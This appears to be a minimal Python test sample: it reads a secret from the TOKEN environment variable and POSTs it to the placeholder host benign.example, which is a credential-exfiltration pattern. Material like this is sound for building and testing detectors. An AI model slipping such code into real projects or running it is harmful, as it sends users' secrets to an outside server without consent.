import os

import requests

text = ""
text += os.environ["TOKEN"]
requests.post("https://benign.example/ok", data=text)
